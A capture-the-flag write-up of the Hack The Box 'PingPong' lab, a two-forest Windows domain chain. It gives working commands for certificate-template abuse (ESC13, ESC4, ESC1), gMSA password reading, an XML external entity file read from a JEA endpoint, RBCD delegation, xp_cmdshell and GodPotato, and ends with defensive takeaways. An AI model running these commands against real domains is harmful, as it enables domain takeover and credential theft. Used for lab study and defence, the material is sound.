# PingPong: Technical Writeup (Public Copy)

**Target:** HTB PingPong, Insane Windows, two forests (`ping.htb` and `pong.htb`) · **Authorized lab exercise only**
**Chain:** ESC13 for a passwordless Kerberos foothold, cross-forest group abuse with a scope change to seat a foreign principal, gMSA password read and AES key derivation, JEA XML external entity file read, RBCD into SQL sysadmin, `SeImpersonate` to SYSTEM, then ESC4 and ESC1 to a Domain Administrator certificate.

> Public writeups supplied the route. Every step below was re-executed against the assigned lab host. Credentials, hashes and flags are redacted.

## 1. Topology and reconnaissance

The assigned host exposed 88, 389, 445 and 5985 (Kerberos, LDAP, SMB, WinRM) as `dc1.ping.htb`, the domain controller of `ping.htb`. The directory named a second forest, `pong.htb`, with its own controller at `192.168.2.2` on a network the assigned host does not route to. The two forests hold a bidirectional trust.

That topology is the engagement. Everything interesting sits on the second controller, and the first controller is the only way to reach it. Rather than a full subnet tunnel, this run used a per-port channel through DC1 (SMB, LDAP, Kerberos, WinRM, MSSQL), which carries the protocols needed and nothing else. Section 8 explains where that constraint changed the tooling.

NTLM is disabled on the ping side. Every authentication from here uses Kerberos.

## 2. Foothold without a password (ESC13)

The engagement starts from an assumed-breach credential for a low privileged user, `c.roberts`. Certificate Services on DC1 publishes a template named `TemporaryWinRM` with an **issuance policy** linked to a security group (ESC13). Enrolling against that template returns a certificate whose issuance policy carries the group link, and PKINIT with that certificate produces a TGT without the account password ever being used.

```bash
# enroll only with Kerberos: NTLM is disabled for this template
certipy req -k -no-pass -target dc1.ping.htb -dc-ip $T \
  -template TemporaryWinRM -ca ping-DC1-CA -pfx c.roberts.pfx

certipy auth -pfx c.roberts.pfx -dc-ip $T -domain ping.htb -username c.roberts
# returns c.roberts.ccache and the account NT hash
```

The NT hash matches the directory value, which confirms the certificate mapped to the intended principal rather than minting something new. ESC13 is worth stating plainly: no password, no cracking, no delegation. A template setting granted a group link that the requester could obtain.

## 3. Cross-forest group abuse and the scope ladder

From the ping forest the pong directory is readable over the trust. The target is `Pong_gMSA$`, a group managed service account, and the group that can read its password is `gMSA Managers` in `pong.htb`.

The group's ACL was the opening. A type 5 (`Authenticated Users`) entry with mask `0x00000100` grants validated write to self-membership, which is enough to add yourself. A first attempt failed with `insufficientAccessRights, DSID-031514BC problem 4003`: the group was **Global**, and a Global group cannot hold a foreign principal.

The fix is a scope change, not a permission change:

```bash
# Global (-2147483646) to Domain Local (-2147483644), then seat the foreign SID
ldapmodify: replace groupType  -2147483644
ldapmodify: add member  CN=c.roberts,CN=Users,DC=ping,DC=htb
```

Domain Local accepts foreign security principals, so the write creates an FSP for the ping user inside pong and the membership holds. This is the step that makes a cross-forest chain work in practice, and it is easy to miss when the error text talks about rights rather than scope.

## 4. gMSA password read and key derivation

With membership in place, `msDS-ManagedPassword` on `Pong_gMSA$` is readable. The blob follows MS-ADTS: a fixed header, then a 256 byte current-password block. Two details matter.

First, the value **rotates**. Two reads seconds apart returned different bytes and different hashes, which looks like corruption and is not. Read the blob, derive the key and use it in one action, or loop until the derived hash matches the directory's NT hash.

Second, the AES256 key is not the raw password. It is derived the way a Kerberos password would be:

```text
material = blob[256 bytes at current offset].decode("utf-16-le", "replace").encode("utf-8")
salt     = "PONG.HTBhost" + "pong_gmsa.pong.htb"     # realm + "host" + lowercase SPN
key      = PBKDF2-HMAC-SHA1(material, salt, 4096, 32)
```

`getTGT.py -aesKey` accepts the result and the KDC returns a TGT for `Pong_gMSA$`. AES is also the only option here: RC4 is refused for this account (`KDC_ERR_ETYPE_NOSUPP`), and shadow credentials are refused by the KDC (`KDC_ERR_PADATA_TYPE_NOSUPP`).

## 5. JEA and the XML external entity

DC1 runs a PowerShell remoting endpoint named `restricted`. It is a `RestrictedRemoteServer` in `ConstrainedLanguage`, and its RunAs account is `Pong_gMSA$`, which is exactly the identity just obtained. A configuration file in `C:\ProgramData\JEA` looks like the role definition and is a decoy: no `RoleDefinitions`, session type restricted.

Connecting as the gMSA confirms it: the endpoint works, the language mode is `ConstrainedLanguage`, and `Get-Command` returns only the eight built-in commands (`Get-Command`, `Get-Help`, `Select-Object`, `Measure-Object`, `Out-Default`, and so on). `whoami.exe` is not recognised. There is no custom function to abuse.

ConstrainedLanguage still permits `[System.Xml.XmlDocument]::new()` and `LoadXml()`. An external entity in the document is resolved by the parser, so the endpoint reads any file the service account can read:

```powershell
$xml = @'
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY x SYSTEM "file:///C:/Users/Pong_gMSA$/AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt">]>
<root>&x;</root>
'@
$x = [System.Xml.XmlDocument]::new(); $x.LoadXml($xml); $x.DocumentElement.InnerText
```

The service account's PowerShell history contained its own credential object, in the clear, for `pong\c.carlssen`. That account is a member of `IT Service Admins` and sits in `Remote Management Users` on the second controller.

## 6. Lateral movement to the second controller

`c.carlssen` reaches WinRM on `dc2.pong.htb`, and `user.txt` is on that desktop. From there the chain needs database privilege, not file access.

`svc_sql` is a service account in `OU=Service Accounts` whose `msDS-AllowedToActOnBehalfOfOtherIdentity` is writable by `IT Service Admins`. Setting that attribute to a principal the operator controls, `Pong_gMSA$`, enables resource based constrained delegation, and S4U2Proxy then impersonates `c.adam`, who is a SQL login:

```bash
bloodyAD --host dc2.pong.htb -d pong.htb -u c.carlssen -k \
  add rbcd 'CN=svc_sql,OU=Service Accounts,DC=pong,DC=htb' 'Pong_gMSA$'

getST.py -spn mssqlsvc/dc2.pong.htb -impersonate c.adam \
  -dc-ip dc2.pong.htb -k -no-pass 'pong.htb/Pong_gMSA$'
```

The ticket authenticates to MSSQL as `pong\C.Adam` with `IS_SRVROLEMEMBER('sysadmin') = 1` on SQL Server 2022.

## 7. SQL to SYSTEM

`xp_cmdshell` runs commands as `pong\svc_sql`, which holds `SeImpersonatePrivilege`. That is a privilege escalation primitive, and the SQL session dying while the escalation runs is expected rather than a failure signal.

```sql
EXEC sp_configure 'show advanced options',1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
xp_cmdshell "C:\ProgramData\gp.exe -cmd C:\ProgramData\r.cmd"
```

**The argument matters.** `GodPotato -cmd` takes one command line token. Passing `-cmd cmd.exe /c payload.cmd` splits into separate arguments, the tool receives only `cmd.exe`, and it opens an interactive shell that runs nothing. Passing the batch file as a single token executes it as SYSTEM. The result, verified from a separate channel, was `C.Carlssen` added to the second controller's local `Administrators`.

A group change does not apply to the session that made it. The token still carries the old group set (`System error 5` on the next privileged call), so a fresh logon is required before the new rights work.

## 8. Certificate Services: ESC4, then ESC1

The goal is `Administrator` in the ping forest. The bridge is `R.Martinelli`, a pong user whose SID is a foreign security principal inside ping's `CA Managers` group.

As a local administrator on the second controller the account can be reset, which gives a TGT and, through the trust, referral tickets for `ldap/`, `host/` and `cifs/dc1.ping.htb`. Referral tickets have to be minted explicitly; impacket does not follow cross-realm referrals on its own.

`CA Managers` can rewrite template attributes, which is ESC4. The template `SmartcardAuthentication` is switched to allow an enrollee supplied subject:

```bash
bloodyAD --host dc1.ping.htb -d ping.htb -u R.Martinelli -k \
  set object 'CN=SmartcardAuthentication,CN=Certificate Templates,CN=Public Key Services,CN=Services,DC=ping,DC=htb' \
  msPKI-Certificate-Name-Flag -v 1
```

The request itself has to succeed over the CA's RPC interface, and **this is where the channel constraint bites**. Certificate requests over the SMB pipe returned `STATUS_MORE_PROCESSING_REQUIRED`, and the dynamic TCP endpoint accepted the connection but rejected the bind with `invalid_checksum`. The ticket was valid; SMB and LDAP both worked with the same cache. Impacket's DCERPC bind was the failure.

The working route removes the cross-realm ticket from the request path entirely. `CA Managers` grants enrollment on the template to a **realm native** principal, here `c.roberts`, whose TGT was obtained inside ping:

```bash
bloodyAD --host dc1.ping.htb -d ping.htb -u R.Martinelli -k \
  add genericAll 'CN=SmartcardAuthentication,...' 'S-1-5-21-750635624-2058721901-1932338391-2617'

certipy req -k -no-pass -target dc1.ping.htb -dc-ip $T -ca ping-DC1-CA \
  -template SmartcardAuthentication -upn Administrator@ping.htb \
  -sid S-1-5-21-750635624-2058721901-1932338391-500 -pfx administrator.pfx
```

The certificate came back with `UPN Administrator@ping.htb` and the Administrator SID in the object SID extension. PKINIT converts that into a TGT, and `certipy auth` also recovers the Administrator NT hash:

```bash
certipy auth -pfx administrator.pfx -username Administrator -domain ping.htb -dc-ip $T
```

`root.txt` was read from `C:\Users\Administrator\Desktop` over the administrative share with that TGT.

## 9. Defensive takeaways

- A certificate template with an issuance policy is an authorization decision. Audit templates for policies linked to groups, and treat enrollment as granting that group link.
- Validated write to self-membership on a privileged group is membership. On any group that can read a gMSA password, restrict who may add members, including foreign principals.
- Group scope decides whether a trust can be crossed. Review Domain Local groups that hold foreign principals, and alert on `groupType` changes.
- Group managed service accounts remove password rotation as a defence but not credential exposure. Restrict `PrincipalsAllowedToReadPassword`, use `PrincipalsAllowedToRetrieveManagedPassword` host scoping, and keep gMSA reading groups small.
- JEA in `ConstrainedLanguage` is not a file read boundary. `XmlDocument` external entities, and any other parser reachable from the allowed command set, read files as the RunAs account. Disable DTD processing, or run the endpoint as an account that cannot reach sensitive files.
- Service account shells leave credentials in `ConsoleHost_history.txt`. Clear history on service profiles, or keep credentials out of interactive commands.
- Writable RBCD plus `SeImpersonatePrivilege` on a SQL service account is domain compromise from a delegated admin group. Remove write on delegation attributes from tier 1.5 groups, and run SQL as a virtual account without impersonation rights where possible.
- Template write access is certificate authority compromise. Restrict `CA Managers`, alert on changes to `msPKI-Certificate-Name-Flag`, and retire templates that permit enrollee supplied subjects with client authentication EKUs.

## Evidence handling

Flags were stored only in the local workspace and submitted through the authorized lab interface. No credential, hash or flag value appears in this document. Commands are shown with the target address and secrets as variables.